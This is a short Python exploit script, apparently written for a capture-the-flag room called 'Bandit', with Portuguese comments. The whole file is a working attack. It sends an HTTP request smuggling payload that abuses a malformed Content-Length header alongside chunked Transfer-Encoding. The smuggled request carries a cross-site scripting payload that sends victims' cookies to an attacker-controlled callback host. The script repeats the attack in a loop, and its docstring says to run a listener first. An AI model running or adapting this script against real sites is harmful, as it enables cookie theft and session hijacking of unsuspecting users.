#!/usr/bin/env python3
"""Envia o request smuggling usado na sala Bandit.

Uso: python3 bandit_smuggle.py <IP_WEB> <IP_VPN:PORTA> [TENTATIVAS]
Escute a porta antes de executar: python3 -m http.server <PORTA> --bind <IP_VPN>
"""

import socket
import sys
import time
from urllib.parse import quote


def main() -> None:
    if len(sys.argv) not in (3, 4):
        raise SystemExit(__doc__)

    host, callback = sys.argv[1:3]
    attempts = int(sys.argv[3]) if len(sys.argv) == 4 else 10
    xss = (
        '"><script>new Image().src="http://'
        + callback
        + '/?c="+encodeURIComponent(document.cookie)</script>'
    )
    path = "/?filter=" + quote(xss, safe="")
    smuggled = f"0\r\n\r\nGET {path} HTTP/1.1\r\nSth:\r\n".encode()
    outer = (
        "GET / HTTP/1.1\r\n"
        "Host: bandit.escape\r\n"
        "Accept: */*\r\n"
        "Connection: keep-alive\r\n"
        f"Content-Length : {len(smuggled)}\r\n"
        "Transfer-Encoding: chunked\r\n\r\n"
    ).encode()

    for index in range(1, attempts + 1):
        try:
            with socket.create_connection((host, 80), timeout=3) as connection:
                connection.settimeout(3)
                connection.sendall(outer + smuggled)
                status = connection.recv(4096).split(b"\r\n", 1)[0]
                print(index, status.decode(errors="replace"))
        except (OSError, TimeoutError) as exc:
            print(index, exc)
        time.sleep(0.1)


if __name__ == "__main__":
    main()
